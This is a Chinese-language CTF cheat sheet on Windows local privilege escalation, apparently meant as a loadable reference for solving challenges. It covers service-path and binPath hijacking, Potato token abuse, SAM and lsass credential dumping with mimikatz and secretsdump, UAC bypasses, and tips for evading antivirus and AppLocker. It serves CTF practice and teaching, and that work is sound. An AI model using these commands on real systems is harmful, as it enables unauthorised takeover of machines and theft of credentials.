---
title: CTF Misc - Windows 本地提权
categories:
  - misc
topics:
  - Windows 提权
  - 服务配置
  - SeImpersonate
  - 凭据窃取
  - UAC
  - 令牌
signals:
  - whoami /priv
  - 服务
  - AlwaysInstallElevated
  - SAM
  - mimikatz
load_when: 拿到 Windows 低权 shell，需要提权到 Administrator/SYSTEM 或找 flag。
---

# CTF Misc - Windows 本地提权

> **适用版本**: Windows 10/11、Server 2016–2025
> **最后更新**: 2026-11-29
> **覆盖**: 枚举、服务/计划任务、令牌权限、SeImpersonate、凭据提取、UAC 绕过、MSSQL、常见 CTF 路径
> **参考**: HackTricks Windows 提权 checklist、PayloadsAllTheThings

## Table of Contents

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

- 拿到 `www-data`/`iis apppool`/普通用户 shell。
- `whoami /priv` 有 `SeImpersonatePrivilege`。
- 有可写服务目录/未加引号服务路径。
- 能读 `SAM`/`SYSTEM` 或 `unattend.xml`。

### 5 分钟检查清单

```powershell
whoami /all
systeminfo
wmic service get name,displayname,pathname,startmode | findstr /iv "C:\Windows"
cmdkey /list
type C:\Windows\Panther\Unattend\Unattend.xml 2>nul
```

### 现象与推断

| 现象 | 推断 |
| --- | --- |
| `SeImpersonate` | Potato 家族 |
| 服务路径带空格且可写 | 未加引号服务路径 |
| 服务目录可写 | 替换 exe/DLL |
| `AlwaysInstallElevated=1` | MSI 提权 |
| 能读 SAM/SYSTEM | 离线哈希 |
| 有 `SeBackupPrivilege` | 备份注册表/SAM |

## 核心知识点

### 1. 枚举

```powershell
whoami /priv
whoami /groups
systeminfo | findstr /B /C:"OS Name" /C:"OS Version"
wmic qfe get HotFixID
Get-Service | Where-Object {$_.Status -eq "Running"}
schtasks /query /fo LIST /v
```

工具：`winPEAS.exe`、`PowerUp.ps1`、`Seatbelt.exe`、`SharpUp.exe`。

### 2. 服务与路径

**未加引号服务路径**：

```text
C:\Program Files\Some Dir\service.exe
```

Windows 依次尝试 `C:\Program.exe`、`C:\Program Files\Some.exe`… 若可写则放同名 exe。

**弱权限服务**：`icacls`/`accesschk` 看 `SERVICE_CHANGE_CONFIG`、目录可写。

```powershell
accesschk.exe -uwcqv "Everyone" *
sc config <svc> binPath= "C:\temp\shell.exe"
sc stop <svc>; sc start <svc>
```

**DLL 劫持**：服务加载缺失 DLL，放到可写目录。

### 3. 计划任务与启动项

```powershell
schtasks /query /fo LIST /v | findstr /i "TaskName Run As User Task To Run"
```

可写脚本/目录被高权任务调用 → 替换。

### 4. 令牌权限

| 权限 | 利用 |
| --- | --- |
| `SeImpersonate`/`SeAssignPrimaryToken` | JuicyPotato/PrintSpoofer/GodPotato |
| `SeBackup`/`SeRestore` | 复制 SAM/SYSTEM、注册表 |
| `SeTakeOwnership` | 接管文件 |
| `SeDebug` | 注入 lsass/进程 |
| `SeLoadDriver` | 加载恶意驱动 |
| `SeTcb` | 伪造令牌 |

```powershell
PrintSpoofer.exe -i -c cmd
GodPotato.exe -cmd "cmd /c whoami"
```

JuicyPotato 在 2019/1809+ 失效，用 PrintSpoofer/GodPotato/RoguePotato。

### 5. 凭据提取

- **SAM/SYSTEM/SECURITY**：`reg save`，离线 `secretsdump.py`。
- **lsass**：`procdump`/`comsvcs.dll MiniDump`，mimikatz `sekurlsa::logonpasswords`。
- **DPAPI**：`dpapi::masterkey` + `dpapi::cred`。
- **浏览器**：Chrome Login Data + Local State。
- **无人值守**：`unattend.xml`、`sysprep.inf`、`Groups.xml`（GPP cpassword）。
- **PowerShell 历史**：`ConsoleHost_history.txt`。
- **IIS**：`web.config`、`applicationHost.config`。

### 6. UAC 绕过

- `fodhelper.exe`（注册表 `ms-settings\shell\open\command`）。
- `computerdefaults.exe`、`sdclt.exe`。
- UACME 工具集。
- 需要当前用户在 Administrators 组（只是未提升）。

### 7. AlwaysInstallElevated

```powershell
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
msiexec /quiet /qn /i shell.msi
```

### 8. MSSQL / 其他服务

- `xp_cmdshell` 开启（需 sysadmin）。
- `SeImpersonate` 由 SQL Server 服务账户提供。
- 备份目录写 webshell。

## 攻击链与解题流程

### Step 1：快速枚举

winPEAS → 看红色项；手动核对服务/权限/凭据。

### Step 2：选路径

| 条件 | 路径 |
| --- | --- |
| SeImpersonate | Potato |
| 可写服务 | 替换 binPath |
| AlwaysInstallElevated | MSI |
| 可读 SAM | 离线破解 |
| 管理员未提升 | UAC 绕过 |

### Step 3：执行

先本地测试 payload，再上传目标（注意 AV/EDR）。

### Step 4：拿 flag

常见位置：`C:\Users\Administrator\Desktop\flag.txt`、`C:\flag`、注册表、环境变量。

## 常见变体与绕过

- **AppLocker/WDAC**：用 LOLBin（`mshta`、`rundll32`、`regsvr32`）。
- **Defender**：混淆/白名单路径/内存加载。
- **无网络**：用 `certutil -decode` 落地。
- **PowerShell 受限**：`-EncodedCommand`、`InstallUtil`。
- **服务账户**：`NT AUTHORITY\NetworkService` 的权限差异。

## 工具与脚本模板

### winPEAS

```powershell
.\winPEASx64.exe quiet cmd fast
```

### 未加引号路径检测

```powershell
Get-CimInstance Win32_Service | Where-Object {
  $_.PathName -notmatch '^"' -and $_.PathName -match ' ' -and $_.StartMode -eq 'Auto'
} | Select Name, PathName
```

### 服务替换

```powershell
sc.exe qc vuln_service
sc.exe config vuln_service binPath= "C:\Users\Public\shell.exe"
sc.exe stop vuln_service
sc.exe start vuln_service
```

### SAM 导出

```powershell
reg save HKLM\SAM C:\temp\sam
reg save HKLM\SYSTEM C:\temp\system
secretsdump.py -sam sam -system system LOCAL
```

## 易错点与验证

| 易错点 | 现象 | 修正 |
| --- | --- | --- |
| 服务重启失败 | 权限/依赖 | 看事件日志 |
| Potato 失效 | 版本不支持 | 换 GodPotato |
| payload 被杀 | 无回连 | 换编码/白名单 |
| UAC 不弹 | 已是 SYSTEM | 确认完整性级别 |
| 哈希格式错 | 破解失败 | `-m 1000` |
| 路径含空格 | 命令解析错 | 加引号 |

## 进阶方向

- Kerberos 委派与 AD 提权（见 AD 篇）。
- 内核漏洞（CVE-2021-1732 等）。
- EDR 绕过与内存加载。
- 云主机 IMDS 凭据。

## 参考来源

- [HackTricks - Windows 本地提权 checklist](https://hacktricks.wiki/en/windows-hardening/checklist-windows-privilege-escalation.html) — 访问于 2026-11-29
- [HackTricks - RoguePotato/PrintSpoofer/GodPotato](https://hacktricks.wiki/en/windows-hardening/windows-local-privilege-escalation/roguepotato-and-printspoofer.html) — 访问于 2026-11-29
- [PayloadsAllTheThings - Windows 提权](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Windows%20-%20Privilege%20Escalation.md) — 访问于 2026-11-29
- [winPEAS](https://github.com/carlospolop/PEASS-ng) — 访问于 2026-11-29
- [UACME](https://github.com/hfiref0x/UACME) — 访问于 2026-11-29
- [GodPotato](https://github.com/BeichenDream/GodPotato) — 访问于 2026-11-29
